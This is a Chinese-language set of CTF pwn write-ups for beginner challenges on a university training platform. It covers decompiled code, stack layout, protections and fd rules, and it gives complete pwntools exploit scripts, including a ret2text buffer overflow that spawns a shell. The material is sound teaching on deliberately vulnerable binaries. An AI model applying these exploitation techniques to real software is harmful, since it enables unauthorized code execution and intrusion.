---
aliases:
  - "/knowledge/class/1_2025moe/%E9%9D%99%E6%80%81/1_moectf/"
---
网址：https://ctf.xidian.edu.cn/training/22?challenge=855
虚拟机下载链接： https://pan.baidu.com/s/10vhfcVcDafTi1KQcSWJlJA?pwd=adis 提取码: adis

---

# 0 二进制漏洞审计入门指北

## 知识点

- 什么是 pwn（二进制漏洞审计），和 Web / Crypto 的区别
- 拿到一个 ELF 之后的标准分析流程
- `scanf` 与 `read` 的行为差异
- 小端序（little-endian）
- C 字符串以 `\0` 结尾这件事为什么会影响校验
- `strcmp` 的逐字节比较语义
- 四大保护机制（PIE / Canary / NX / RELRO）分别防什么
- 「硬编码的全局变量」可以直接从数据段里读出来

这题不涉及内存破坏，纯粹是「把程序逻辑读懂，然后把字节摆对」。

## IDA 反编译

`main`：

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  int  v4;        // [rsp+Ch] [rbp-74h] BYREF  —— 口令
  char buf[100];  // [rsp+20h] [rbp-70h] BYREF —— 第二关的输入

  setvbuf(stdin,  0, 2, 0);
  setvbuf(stdout, 0, 2, 0);
  setvbuf(stderr, 0, 2, 0);

  puts("Guess who am i!");
  print_desc();                                    // 读 image.txt 打 ASCII 画
  puts("Before u answer me,solve some bypass function!");
  puts("First,you need to tell me the password.");

  __isoc99_scanf("%d", &v4);                       // ① 读口令
  if ( v4 != passwd )                              // passwd 是全局变量
  {
    puts("Maybe you should recall what the password is!");
    exit(1);
  }

  puts("Right!Then,give the answer.");
  read(0, buf, 0x64u);                             // ② 读 100 字节
  if ( !(unsigned int)bypass(buf) )                // ③ 校验
  {
    puts("You are right!Now i give u what u want!");
    backdoor();                                    // ④ 后门
  }
  return 0;
}
```

`bypass`：

```c
__int64 __fastcall bypass(__int64 a1)
{
  int v2;  // [rsp+1Ch] [rbp-14h]

  if ( !a1 )
    return 0LL;
  v2 = *(_DWORD *)a1;                                   // 取前 4 字节当 int
  if ( v2 != 0xDEADBEEF
    || strcmp((const char *)(a1 + 4), "shuijiangui") )  // 从第 5 字节起比字符串
  {
    puts("Something wrong");
    return 1LL;                                         // 返回非 0 → 不放行
  }
  return 0LL;                                           // 返回 0 → 放行
}
```

`passwd` 的初值在 `.data` 段的 `0x4010`：

```bash
objdump -s -j .data ./pwn
#  4010 4fbf0100        ->  4f bf 01 00  小端序  ->  0x0001bf4f  =  114511
```

## 前置知识（重点）

### 1. pwn 到底在做什么

CTF 的 pwn 方向就是「把一个真实运行的程序打穿」。常见目标有三类：

| 目标 | 说明 |
|---|---|
| 读 flag 文件 | 程序本来没权限/没逻辑读，你让它替你读 |
| 拿 shell | 让程序执行 `system("/bin/sh")`，你就有了一个命令行 |
| 提权 | 从普通用户到 root |

本题属于「拿 shell」：程序里藏了一个 `backdoor()`，只要走到它就给 shell。

### 2. 拿到 ELF 的标准分析流程

```bash
file ./pwn                     # 架构、是否 PIE、静态/动态
pwn checksec ./pwn             # RELRO / Canary / NX / PIE
nm ./pwn | grep -E ' [Tt] '    # 有符号直接看函数名，能省一半时间
objdump -R ./pwn               # 导入了哪些 libc 函数
strings -a ./pwn | head -50    # 找 "/bin/sh"、提示语、flag 路径
```

这题 `not stripped`（没去符号），所以 `nm` 能直接看到 `bypass`、`backdoor`
这些名字——**名字本身就是提示**。

### 3. 四大保护机制先认个脸

| 保护 | 全称 | 防什么 | 本题 |
|---|---|---|---|
| PIE | Position Independent Executable | 代码段地址随机化，防「写死地址跳过去」 | 开 |
| Canary | 栈保护 | 在返回地址前放一个随机值，溢出时会被改坏 | 开 |
| NX | No-eXecute | 栈/堆不可执行，防「往栈上写 shellcode 再跳」 | 开 |
| RELRO | Relocation Read-Only | 保护 GOT 表不被改写 | Full |

**注意：本题四个全开，但依然能打通** —— 因为没有栈溢出，我们只是「按程序要求输入」。
这说明一件事：**保护开满 ≠ 绝对安全，逻辑漏洞同样致命。**

### 4. `scanf` 和 `read` 的区别（很关键）

| | `scanf("%d", &x)` | `read(0, buf, n)` |
|---|---|---|
| 读什么 | 按**格式**解析（`%d` 十进制整数，`%s` 字符串） | **原始字节**，读什么算什么 |
| 遇到换行 | 跳过空白字符，读到数字结束就停 | 换行也算数据，会读进去 |
| 长度 | 由格式决定 | 由 `n` 决定，**不检查缓冲区大小** |
| 结尾 | 数字后面不存 `\0` | 不自动加 `\0` |

本题两关正好各用一个：

- 第一关 `scanf("%d")` → 只能发十进制数字，发二进制没用
- 第二关 `read(0, buf, 0x64)` → 可以发任意字节，包括 `\x00`、`\xef` 这种

**这就是为什么 exp 里第一关用 `sendline("114511")`，第二关用 `sendafter(..., p32(0xdeadbeef)+b"shuijiangui")`。**

### 5. 小端序（little-endian）

x86-64 存多字节整数时，**低位字节放在低地址**。比如 `0xdeadbeef` 在内存里是：

```
低地址 →  高地址
 ef  be  ad  de
```

pwntools 的 `p32(0xdeadbeef)` 就是帮你做这个转换，输出 `b'\xef\xbe\xad\xde'`。

对应的反向操作是 `u32()`（把 4 字节解释成整数），8 字节版本是 `p64` / `u64`——下一题专门讲。

### 6. 为什么 `strcmp` 要求 `\0` 结尾

`strcmp(a, b)` 的语义是：**从第一个字节开始逐个比较，直到遇到 `\0` 或发现不同。**

所以它需要一个「尽头」。如果我们的数据是：

```
de ad be ef | 73 68 75 69 6a 69 61 6e 67 75 69 | 0a ...
             s  h  u  i  j  i  a  n  g  u  i   换行
```

`strcmp` 会比到 `"shuijiangui"` 的 `\0` 时，发现我们这边是 `\n` 而不是 `\0` → **判定不相等**。

所以必须显式补 `\x00`：

```python
p32(0xdeadbeef) + b"shuijiangui\x00"
```

这是新手最容易踩的坑之一：**用 `sendlineafter` 会自动补 `\n`，而 `\n` 会顶在 `\0` 该在的位置**，
导致比较失败。

### 7. 为什么硬编码口令能直接读出来

`passwd` 是**静态初始化的全局变量**，编译时就写进了 `.data` 段。程序加载时直接 mmap 进来，
不需要任何运行时计算。所以 `objdump -s -j .data` 一看就知道。

对比一下：如果它是 `int passwd = rand();` 在 `main` 里赋值的，那就必须动态跑起来才知道。
**「静态初始化」和「运行时赋值」是两回事，看到全局变量先想这一点。**

## EXP

```python
from pwn import *
context(arch='amd64', os='linux', log_level='info')

io = process("./pwn")

# 第一关：scanf("%d") 读口令，与全局 passwd(0x4010)=0x1bf4f=114511 比较
io.sendline("114511")

# 第二关：read(0, buf, 0x64) 之后交给 bypass()
#   bypass 要求 *(int*)buf == 0xdeadbeef 且 strcmp(buf+4, "shuijiangui") == 0
payload  = p32(0xdeadbeef)
payload += b"shuijiangui\x00"        # 必须补 \0，否则 strcmp 比不过
io.sendafter("give the answer.", payload)

io.interactive()
```

---

# 1 ez_u64

## 知识点

- 内存中整数的存放方式（小端序）与「字节 ↔ 整数」互转
- `write(1, &num, 8)` 是**原始字节输出**，不是格式化输出
- pwntools 的 `u64()` / `p64()` 到底是什么
- `recv` / `recvn` / `recvuntil` / `recvline` 的区别（**本题生死线**）
- `scanf("%zu")` 的解析规则
- `/dev/urandom` 与运行时随机

## IDA 反编译

`vuln`：

```c
int vuln()
{
  char v1[8];  // [rsp+0h] [rbp-10h] BYREF

  puts("Ya hello! Let's play a game.");
  printf("Guess which number I'm thinking of.");
  printf("Here is the hint.");
  write(1, &num, 8u);              // ★ 把 num 的 8 字节原始数据写到 stdout
  printf("\n> ");

  __isoc99_scanf("%zu", v1);       // 读一个无符号十进制整数
  if ( *(_QWORD *)v1 == num )      // 和 num 比 8 字节
  {
    puts("Win!");
    system("/bin/sh");
  }
  else
  {
    puts("Wrong answer!Try pwntools u64?");
  }
  return 0;
}
```

`num` 是全局变量（`0x4050`），由 `init()` 从 `/dev/urandom` 读 8 字节填充：

```c
int init()
{
  FILE *v0;

  setvbuf(stdin,  0, 2, 0);
  setvbuf(stdout, 0, 2, 0);
  setvbuf(stderr, 0, 2, 0);
  v0 = fopen("/dev/urandom", "r");
  fread(&num, 8uLL, 1uLL, v0);     // 随机 8 字节
  fclose(v0);
  return 0;
}
```

题目名字 `ez_u64` 和那句 `Try pwntools u64?` 已经把答案写在脸上了。

## 前置知识（重点）

### 1. 整数在内存里长什么样

一个 64 位无符号整数占 8 字节。假设 `num = 0x1122334455667788`，
内存里从低地址到高地址是：

```
88  77  66  55  44  33  22  11
↑                             ↑
低地址                      高地址
```

这就是**小端序**：低位字节在低地址。

`write(1, &num, 8)` 把这块内存**原样**发给 stdout，所以你在终端里收到的字节流就是
`b'\x88\x77\x66\x55\x44\x33\x22\x11'`。

它**不是** `"1234605616436508552"` 这样的十进制字符串——`write` 不做任何格式化。

### 2. `u64()` 到底做了什么

`u64` 是 **unpack 64-bit**：把 8 个字节按小端序解释成一个无符号 64 位整数。

```python
>>> from pwn import *
>>> u64(b'\x88\x77\x66\x55\x44\x33\x22\x11')
0x1122334455667788
```

它和 `p64` 互为逆运算：

```python
>>> p64(0x1122334455667788)
b'\x88wfUD3"\x11'
>>> u64(p64(0x1122334455667788)) == 0x1122334455667788
True
```

一句话记法：**`p64` = 整数 → 字节，`u64` = 字节 → 整数。** 数字结尾表示位宽。

还有配套的一族：

| 函数 | 位宽 | 说明 |
|---|---|---|
| `p8/p16/p32/p64` | 1/2/4/8 字节 | pack，整数 → bytes |
| `u8/u16/u32/u64` | 1/2/4/8 字节 | unpack，bytes → 整数 |
| `p32(0x41, sign=True)` | — | 有符号打包 |

### 3. ★ `recv` 家族的区别（本题生死线）

这是本题唯一真正的难点。`num` 是随机 8 字节，**其中很可能包含 `0x0a`（换行符）**。

| 函数 | 行为 | 本题是否可用 |
|---|---|---|
| `recvline()` | 读到 `\n` **为止**（不含 `\n`） | ❌ 遇到 `0x0a` 就截断，只拿到半个数 |
| `recvuntil(b'x')` | 读到出现 `x` 为止 | ❌ 同理，且我们不知道提前是什么 |
| `recv(n)` | 最多读 n 字节，**可能少读** | ⚠️ 不一定读满 |
| **`recvn(n)`** | **精确读满 n 字节**，不够就继续等 | ✅ **本题必须用它** |

此外 `recv` 默认会受 `timeout` 影响，网络抖动时容易少读；`recvn` 是「不读满不返回」，更稳。

```python
io.recvuntil(b"Here is the hint.")   # 先精确定位到泄露前的位置
raw = io.recvn(8)                     # 再精确读 8 字节
ans = u64(raw)                        # 小端序解释成整数
```

> **判断泄露点在哪**：IDA 里看 `write(1, &num, 8)` 前面紧挨着哪个 `printf`/`puts`，
> 就以那句话为锚点。本题是 `printf("Here is the hint.")`。

### 4. `scanf("%zu")` 要什么格式

`%zu` 是「`size_t` 类型的无符号十进制」。所以：

- 要给**十进制字符串**：`b"12345678901234567"`
- 不能给二进制：`p64(ans)` 发过去是乱码字节，`scanf` 直接解析失败

```python
io.sendlineafter(b'>', str(ans).encode())     # ✅
# io.sendafter(b'>', p64(ans))                # ❌
```

### 5. 为什么答案不能硬编码

`num` 由 `/dev/urandom` 生成，**每次运行都不一样**。
所以这题的本质是：**程序把答案告诉你了，你要读懂它说了什么。**

这是 pwn 里非常常见的一类——「信息泄露」。后面 `认识libc` 那题泄露的是地址，
本题泄露的是数据，套路完全一样：

```
程序把某个值写到 stdout  →  你用合适的函数精确读出来  →  转成正确的类型  →  回填
```

### 6. `sendlineafter` vs `sendafter`

| | 会补 `\n` 吗 |
|---|---|
| `sendlineafter(a, b)` | **会** |
| `sendafter(a, b)` | 不会 |

对 `scanf` 类输入，补 `\n` 无害（正好结束一行）。
对 `read` 类输入，补 `\n` 会**多写一个字节**，可能破坏栈布局或校验。
本题两处都是 `scanf`，用 `sendlineafter` 没问题。

## EXP

```python
from pwn import *
context(arch='amd64', os='linux', log_level='info')

io = process("./pwn")

io.recvuntil(b"Here is the hint.")   # 泄露前的那句话
raw = io.recvn(8)                     # ★ 精确读 8 字节（不能用 recvline）
ans = u64(raw)                        # ★ 小端序 → 整数
log.info(f"num = {ans} (0x{ans:x})")

io.sendlineafter(b'>', str(ans).encode())   # scanf("%zu") 要十进制字符串
io.interactive()
```

---

# 1 find it

## 知识点

- 文件描述符（fd）是什么，0 / 1 / 2 分别代表什么
- Linux「一切皆文件」的设计
- `open` / `read` / `write` / `close` / `dup` 的语义
- **fd 分配规则：永远返回「当前最小的空闲 fd」**
- 为什么 `close(1)` 之后 `open` 会拿到 1
- 标准输入输出的重定向本质

这题没有任何内存破坏，**纯粹考操作系统常识**。

## IDA 反编译

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  int  v3;       // eax
  char buf[40];  // [rsp+10h] [rbp-30h] BYREF  —— 存文件名

  init();

  v3 = dup(1);                                        // ① 复制 stdout
  write(v3, "I've hidden the fd of stdout. Can you find it?\n", 0x2Fu);
  close(1);                                           // ② 关掉真正的 stdout

  __isoc99_scanf("%d", &fd1);                         // ③ Q1：stdout 在哪个 fd？
  write(fd1, "You are right.What would you like to see?", 0x2Au);

  __isoc99_scanf("%s", buf);                          // ④ Q2：想看什么文件？
  open(buf, 0);                                       // ⑤ open 会返回几号 fd？

  write(fd1, "What is its fd?", 0x10u);
  __isoc99_scanf("%d", &fd2);                         // ⑥ Q3：文件在哪个 fd？
  read(fd2, &buf_global, 0x50u);                      // ⑦ 读文件
  write(fd1, &buf_global, 0x50u);                     // ⑧ 打到终端

  return 0;
}
```

注意两个 `buf` 不是同一个：

- `buf[40]` 在栈上（`rbp-0x30`），只用来存**文件名**
- `buf_global` 在 `.bss`（`0x4080`），用来存**读到的文件内容**

## 前置知识（重点）

### 1. 什么是文件描述符

Linux 的设计哲学是「**一切皆文件**」：普通文件、目录、管道、socket、终端、甚至设备，
在程序眼里都是「一个可以被 read/write 的东西」。

内核为每个进程维护一张 **fd 表**（本质是一个数组），下标就是 fd（非负整数）：

```
fd 表（进程级）
 ┌────┬──────────────────────┐
 │ 0  │ → 标准输入 (stdin)    │
 │ 1  │ → 标准输出 (stdout)   │
 │ 2  │ → 标准错误 (stderr)   │
 │ 3  │ → (空闲 / 已打开)      │
 │ .. │                      │
 └────┴──────────────────────┘
```

程序刚启动时，**0、1、2 一定被占用**：

| fd | 常量 | 方向 | 默认接到哪 |
|---|---|---|---|
| 0 | `STDIN_FILENO` | 读 | 键盘 / 管道 |
| 1 | `STDOUT_FILENO` | 写 | 终端 / 管道 |
| 2 | `STDERR_FILENO` | 写 | 终端 / 管道 |

我们平时说的 `printf("hi")`，底层就是 `write(1, "hi", 2)`。

### 2. ★ fd 分配规则（本题的全部）

**`open()`、`dup()`、`socket()` 等一切「创建 fd」的调用，永远返回当前最小的空闲 fd。**

这一条规则推出来的结论，就是本题三道题的答案：

```
初始: 0,1,2 占用，最小空闲 = 3
      ↓
dup(1)        复制 stdout → 返回 3（最小空闲）
              此时 3 和 1 指向同一个「终端」对象
      ↓
close(1)      释放 1
              此时 0,2,3 占用，最小空闲 = 1
      ↓
open("./flag")  → 返回 1（最小空闲！）
```

### 3. `dup` 是干什么的

`dup(fd)` = **复制一个有向 fd，返回新的编号**，两个编号指向**同一个底层文件对象**（共享文件偏移）。

```c
int newfd = dup(1);   // newfd 和 1 都能往终端写
```

本题用它的目的很直白：**先把 stdout 备份到 3，再关掉 1**。
这样 1 就空出来了，后面 `open` 就能抢到它。

> 这是 pwn 题里非常常见的套路模型：
> **「把一个已知 fd 藏起来，让你自己推理它去了哪」。**

### 4. 三道问答的完整推理链

**Q1：stdout 现在在哪个 fd？**

`dup(1)` 拿到 3，`close(1)` 把 1 释放了。所以 stdout 的「活口」只剩 **3**。

答 **3**。

> 答 1 会怎样？`write(1, ...)` 往一个已关闭的 fd 写，返回 `-1 (EBADF)`，
> 你就什么输出都看不到了，程序看起来像「卡死」。

**Q2：想看什么文件？**

`open(buf, 0)`，此时最小空闲 fd 是 **1**（刚被 close），所以 flag 会被挂到 fd 1。

文件路径写 `./flag`（题目 cwd 就是 `/home/ctf`，flag 在那儿）。

**Q3：用哪个 fd 读？**

flag 在 **1** 上，所以答 1。

之后 `read(1, buf, 0x50)` 把文件内容读进内存，`write(3, buf, 0x50)` 打到你眼前。

### 5. `open(path, 0)` 的第二个参数

`0` 是 `O_RDONLY`（只读）。其他常用值：

| 值 | 宏 | 含义 |
|---|---|---|
| 0 | `O_RDONLY` | 只读 |
| 1 | `O_WRONLY` | 只写 |
| 2 | `O_RDWR` | 读写 |
| 0x40 | `O_CREAT` | 不存在就创建 |

本题只读，够用。

### 6. 这道题的现实意义

「把 fd 藏起来 / 重定向到别处」在真实场景里很常见：

- `exec 3>&1` 这种 shell 重定向写法，就是手动做 `dup`
- SSRF / 任意文件读取漏洞里，攻击者通过控制 fd 或路径读到敏感文件
- pwn 题里的 `fd_orw`（open-read-write）shellcode，本质就是「自己调 `open` 拿到 fd，
  再 `read` 再 `write`」，和本题是同一套思维

所以这题虽然简单，但**它教的是后面 ORW 类题目的地基**。

## EXP

```python
from pwn import *
context(arch='amd64', os='linux', log_level='info')

io = process("./pwn")

io.sendlineafter(b"find it?", b"3")     # Q1: stdout 的副本在 fd 3
io.sendlineafter(b"",       b"./flag")  # Q2: 想看 flag
io.sendline(b"1")                        # Q3: flag 落在 fd 1

io.interactive()
```

> 第二个 `sendlineafter(b"", ...)` 用空串当锚点：程序 `write` 完 "You are right..." 后
> 直接等 `scanf("%s")`，中间没有别的提示语，用 `b""` 表示「不再额外等待」。

---

# 2 EZtext

## 知识点

- 函数调用栈的结构（`rsp` / `rbp` / 返回地址 / 局部变量）
- 缓冲区溢出的原理：`read` 长度大于缓冲区
- **返回地址的偏移怎么算**（本题核心）
- `ret` 指令做了什么
- **16 字节栈对齐与 `movaps`**（本题最大的坑）
- ret2text：返回到程序自己已有的代码
- PIE 关闭意味着什么

## IDA 反编译

`main`：

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  int v4;  // [rsp+Ch] [rbp-14h] BYREF

  init();
  puts("You need to understand the structure of the stack first.");
  puts("Then how many bytes do you need to overflow the stack?");
  __isoc99_scanf("%d", &v4);       // ★ 长度由我们决定
  overflow(v4);
  return 0;
}
```

`overflow`：

```c
__int64 __fastcall overflow(int a1)
{
  char v2[8];  // [rsp+18h] [rbp-8h] BYREF  ← ★ 缓冲区只有 8 字节

  if ( a1 <= 7 )
  {
    puts("...");                  // 长度不够，直接返回
    return 0;
  }
  read(0, v2, a1);                // ★ read 长度 = a1，完全由我们控制
  puts("OK,I receive your byte.and then?");
  return 0;
}
```

`treasure`（后门）：

```c
int treasure()
{
  puts("Congratulations! You got the secret!");
  system("/bin/sh");              // "/bin/sh" 就在 .rodata 里
  return 0;
}
```

`nm` 结果：

```
0x4011b6 T treasure     ← 目标
0x4011df T overflow     ← 漏洞
```

## 前置知识（重点）

### 1. 函数调用时栈上发生了什么

x86-64 用栈来保存「函数执行完后该回到哪」。一次 `call` 的完整过程：

```c
// 调用方
foo(1, 2);
```

对应的机器行为：

```asm
mov  edi, 1
mov  esi, 2
call foo          ; ← 关键：把「下一条指令的地址」压栈，然后跳过去
```

`call` 等价于：

```asm
push 返回地址      ; rsp -= 8, [rsp] = 返回地址
jmp  foo
```

进入 `foo` 后，函数自己的开场白（prologue）是：

```asm
push rbp           ; 保存调用者的 rbp
mov  rbp, rsp      ; 建立自己的栈帧基址
sub  rsp, 0x20     ; 给局部变量留空间
```

此时的栈（从高地址往低地址）：

```
高地址
  ┌──────────────────┐
  │  调用方的局部变量  │
  ├──────────────────┤
  │  返回地址 (ret)   │  ← rbp+8   ★★ 溢出时最想改的就是这里
  ├──────────────────┤
  │  saved rbp       │  ← rbp+0   调用者的 rbp
  ├──────────────────┤  ← rbp
  │  局部变量 / 缓冲区 │  ← rbp-0x8  本题的 v2[8]
  │                  │
  └──────────────────┘  ← rsp
低地址
```

**关键结论**：局部变量在低地址，返回地址在高地址。
**只要往局部变量里写超长的数据，就会顺着往上覆盖返回地址。**

### 2. 本题的溢出为什么成立

```c
char v2[8];
read(0, v2, a1);   // a1 是用户给的，可以远大于 8
```

两个问题叠加：

1. `read` **不检查缓冲区边界**，你给多少它写多少
2. 长度 `a1` 来自 `scanf`，**完全由攻击者控制**

于是：

```
read 写进 8 字节  →  v2 填满
继续写 8 字节     →  覆盖 saved rbp
继续写 8 字节     →  覆盖返回地址 ★
```

### 3. ★ 偏移怎么算（不要背，要会推）

公式：

```
偏移 = (缓冲区首地址) 到 (返回地址) 的距离
     = (rbp - 0x8) 到 (rbp + 8)
     = 0x8 + 0x8
     = 16
```

用 IDA 的变量注释直接读：

```
char v2[8];  // [rsp+18h] [rbp-8h]
                          ^^^^^^ 这就是「相对 rbp 的偏移」
```

所以：

| 目标 | 相对 rbp | 需要的填充 |
|---|---|---|
| 缓冲区起点 | `rbp-0x8` | — |
| saved rbp | `rbp+0` | 8 字节 |
| **返回地址** | `rbp+8` | **8 + 8 = 16 字节** |

**通用公式**：`偏移 = 0x?? + 8`，其中 `rbp-0x??` 来自 IDA 的变量注释。
本题 `0x8 + 8 = 16`；`认识libc` 那题是 `0x40 + 8 = 72`。

### 4. `ret` 做了什么

```asm
ret   ==   pop rip
```

它从栈顶弹一个值到 `rip`（指令指针），CPU 就跳过去执行。
所以**我们覆盖的那个 8 字节，一旦被 `ret` 弹出，控制流就到我们手里了**。

### 5. ★★ 16 字节栈对齐与 `movaps`（本题最大的坑）

这是新手写 ret2text 最常崩的地方。先看 ABI 规定：

> **函数被 `call` 进入时，`rsp % 16 == 8`。**
>
> 为什么？因为 `call` 压了 8 字节返回地址，而调用前 `rsp` 是 16 对齐的，
> 压完就变成 `%16 == 8`。

编译器依赖这个约定来生成 SSE 指令——特别是：

```asm
movaps xmm0, [rsp+0x??]     ; movaps 要求地址 16 字节对齐！
```

`movaps` 是「移动对齐的 packed single」，**地址不对齐直接 SIGSEGV**。

现在看我们用 `ret` 跳转的情况：

- 正常的 `call treasure` → 进入时 `rsp % 16 == 8` ✅
- 我们的 ROP `ret` 到 `treasure` → 进入时 `rsp` 是多少？取决于溢出前栈的位置，
  很可能 `%16 == 0` ❌

一旦 `%16 == 0`，`treasure` 里调 `system` → `system` 内部的 `movaps` 就炸：

```
Program received signal SIGSEGV, Segmentation fault.
0x00007f... in ?? () from /lib/x86_64-linux-gnu/libc.so.6
```

**看起来像「地址写错了」，其实是「栈没对齐」。**

### 6. 解决办法：塞一个「白吃的 ret」

在返回地址前面插一个**只有 `ret` 的 gadget**，它什么也不干，只是再弹一次栈，
让 `rsp` 前进 8 字节，把 `%16 == 0` 变成 `%16 == 8`：

```python
payload = b'A'*16 + p64(RET_GADGET) + p64(TREASURE)
                    └─ 白吃 8 字节 ─┘
```

这个 gadget 哪来？在程序里找一条孤零零的 `ret`：

```bash
ROPgadget --binary ./pwn | grep ': ret$'
# 0x000000000040101a : ret
```

`0x40101a` 是 `_init` 附近的那个 `ret`，几乎每个 glibc 程序都有。

> **实用判断法**：如果跳到目标函数后里面要调 `system`/`printf` 这类库函数，
> 而你是用 `ret` 覆盖进去的，**先无脑加一个 `ret` 对齐**。
> 加了没事（最多多 8 字节），不加可能崩——试错的成本比推理低。

### 7. ret2text 是什么

「text」指 `.text` 段，也就是**代码段**。ret2text 就是：

> 不注入任何新代码，**直接返回到程序里已有的某段代码**（通常是一个后门函数）。

前提：**PIE 关闭**（程序加载地址固定），才能把 `0x4011b6` 写死。

本题 `PIE: No PIE (0x400000)`，所以 `treasure` 永远在 `0x4011b6`。
如果 PIE 开着，这个地址每次运行都会变，就必须先泄露基址——那是 `认识libc` 的思路。

### 8. 本题的完整攻击链

```
1. scanf 读长度 → 送 32（必须 > 7，才能进入 read 分支）
2. read 读 32 字节 → 我们构造的 payload
3. overflow 执行 leave; ret
4. leave: mov rsp,rbp; pop rbp   → 弹出我们写的 'A'*8
5. ret: pop rip                  → 弹出 0x40101a（对齐 ret）
6. ret: pop rip                  → 弹出 0x4011b6（treasure）
7. treasure 执行 system("/bin/sh")
```

## EXP

```python
from pwn import *
context(arch='amd64', os='linux', log_level='info')

io = process("./pwn")

RET      = 0x40101a     # 纯 ret，用于 16 字节栈对齐
TREASURE = 0x4011b6     # 后门：system("/bin/sh")

io.sendlineafter(b"", b"32")                      # ① 长度必须 > 7
io.sendafter(b"", flat(b"A"*16, RET, TREASURE))   # ② 16 填充 + ret 对齐 + 后门

io.interactive()
```

> 用 `sendafter` 而不是 `sendlineafter`：`read` 按字节读，末尾多一个 `\n`
> 会追加到返回地址后面，把栈写歪。

---

# 2 ezshellcode

## 知识点

- NX 保护是什么，为什么「往栈上写 shellcode」失效了
- `mmap` 与 `mprotect` 的语义
- 内存权限位：`PROT_READ` / `PROT_WRITE` / `PROT_EXEC` 与 RWX
- shellcode 是什么
- **x86-64 的系统调用约定**（`rax` 编号 + `rdi`/`rsi`/`rdx` + `syscall`）
- `execve` 系统调用
- `shellcraft` 与 `context.arch` 的关系

## IDA 反编译

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  int   prot;     // [rsp+4h]  [rbp-1Ch]  ← 即将传给 mprotect 的权限
  int   chosen;   // [rsp+8h]  [rbp-18h]  ← 是否已经选过
  void *addr;     // [rsp+18h] [rbp-8h]   ← mmap 返回的地址
  int   choice;   // [rsp+24h] [rbp+4h]   ← 菜单选择

  init();

  addr = mmap(0LL, 0x1000uLL, 3, 34, -1, 0LL);   // ① 要一页 RW 内存
  if ( addr == (void *)-1LL )
  {
    perror("mmap");
    return 1;
  }
  memset(addr, 0, 0x1000uLL);

  chosen = 0;
  prot   = 0;

  puts("In a ret2text exploit, we can use code in the .text segment.");
  puts("But now, there is no 'system' function available there.");
  puts("How can you get the flag now? Perhaps you should use shellcode.");
  puts("But what is shellcode? What can you do with it? And how can you use it?");
  puts("I will give you some choices. Choose wisely!");

  __isoc99_scanf("%d", &choice);                  // ② 读菜单
  while ( getchar() != '\n' && getchar() != -1 ) ;

  // ③ 四个选项 → 四种权限
  if ( choice == 4 ) { if (chosen==1) puts("You can only make one change!"); prot = 7; chosen = 1; }
  else if ( choice == 3 ) { if (chosen==1) puts("You can only make one change!"); prot = 4; chosen = 1; }
  else if ( choice == 2 ) { if (chosen==1) puts("You can only make one change!"); prot = 3; chosen = 1; }
  else if ( choice == 1 ) { if (chosen==1) puts("You can only make one change!"); prot = 1; chosen = 1; }
  else { puts("Invalid choice. The space remains in its chaotic state."); exit(1); }

  mprotect(addr, 0x1000uLL, prot);                 // ④ 改权限
  puts("You have now changed the permissions of the shellcode area.");
  puts("If you can't input your shellcode, think about the permissions you just set.");

  read(0, addr, 0x1000uLL);                        // ⑤ 读 shellcode
  ((void (*)(void))addr)();                        // ★ ⑥ 直接执行！
  return 0;
}
```

导入表里**没有 `system`**，只有：

```
mmap, mprotect, read, memset, puts, getchar, perror, exit
```

所以这题必须自己写机器码。

## 前置知识（重点）

### 1. NX 保护：为什么不能直接往栈上塞 shellcode

最原始的 pwn 手法是：

```
往栈上写一段 shellcode  →  覆盖返回地址指向栈  →  执行
```

**NX（No-eXecute，也叫 DEP）** 就是针对这个的：内存页有个「可执行」标志位，
栈和堆默认**只有读写权限，没有执行权限**。你一 `ret` 到栈上，CPU 立刻：

```
Program received signal SIGSEGV, Segmentation fault.
```

这也叫「数据不可执行」保护，现代系统默认全开。

### 2. 内存权限位

Linux 的每一页内存都有权限位，用位掩码表示：

| 常量 | 值 | 二进制 | 含义 |
|---|---|---|---|
| `PROT_NONE` | 0 | `000` | 完全不可访问 |
| `PROT_READ` | **1** | `001` | 可读 |
| `PROT_WRITE` | **2** | `010` | 可写 |
| `PROT_EXEC` | **4** | `100` | **可执行** |

可以按位或组合：

| 组合 | 值 | 权限字符串 | 能执行吗 |
|---|---|---|---|
| `READ` | 1 | `r--` | ❌ |
| `READ\|WRITE` | 3 | `rw-` | ❌（NX 生效） |
| `EXEC` | 4 | `--x` | ✅ 但读不到 |
| `READ\|EXEC` | 5 | `r-x` | ✅ |
| **`READ\|WRITE\|EXEC`** | **7** | **`rwx`** | ✅ **全开** |

本题四个选项正好对应：

```
选项 1 → prot = 1  → r--   只能读，read 写不进去，更别说执行
选项 2 → prot = 3  → rw-   能写入，但执行时 SIGSEGV（就是 NX）
选项 3 → prot = 4  → --x   能执行，但 read 时已经没写权限，写不进去
选项 4 → prot = 7  → rwx   ★ 既能写又能执行
```

**所以必须选 4。** 这不是巧合，是题目故意让你理解权限位。

### 3. `mmap` 和 `mprotect`

`mmap` = 「向内核申请一块内存映射」：

```c
void *mmap(void *addr, size_t length, int prot, int flags, int fd, off_t offset);
```

本题参数：

```c
mmap(0,       // addr = NULL，让内核自己挑地址
     0x1000,  // length = 一页（4KB）
     3,       // prot = PROT_READ|PROT_WRITE  ← 先只要 RW
     34,      // flags = 0x22 = MAP_PRIVATE|MAP_ANONYMOUS（不关联文件）
     -1, 0);  // fd/offset 在匿名映射下无意义
```

**注意：申请时只要了 `RW`，没有 `X`。** 这是故意留的坑——
它先把内存给你，但不可执行；然后**给你一次机会**用 `mprotect` 改权限。

`mprotect` = 「修改已有内存的权限」：

```c
int mprotect(void *addr, size_t len, int prot);
```

本题 `mprotect(addr, 0x1000, prot)`，`prot` 就是我们选的那个值。

### 4. shellcode 是什么

**shellcode = 一段能直接执行的机器码字节串。**

名字来自历史：最早的这类 payload 就是用来「弹一个 shell」的，所以叫 shellcode。
现在的含义更广：任何注入后能被执行的机器码都叫 shellcode。

它的特点是：

- 是**纯字节**，没有 ELF 头、没有符号表
- 位置无关（不能依赖固定加载地址）
- 通常很小（几十字节）

### 5. ★ x86-64 系统调用约定

程序里没有 `system`，shellcode 就只能**直接发起系统调用**。x86-64 Linux 的约定：

| 寄存器 | 作用 |
|---|---|
| `rax` | **系统调用号** |
| `rdi` | 第 1 个参数 |
| `rsi` | 第 2 个参数 |
| `rdx` | 第 3 个参数 |
| `r10` | 第 4 个参数 |
| `r8`  | 第 5 个参数 |
| `r9`  | 第 6 个参数 |
| 指令 | **`syscall`** |
| 返回值 | `rax` |

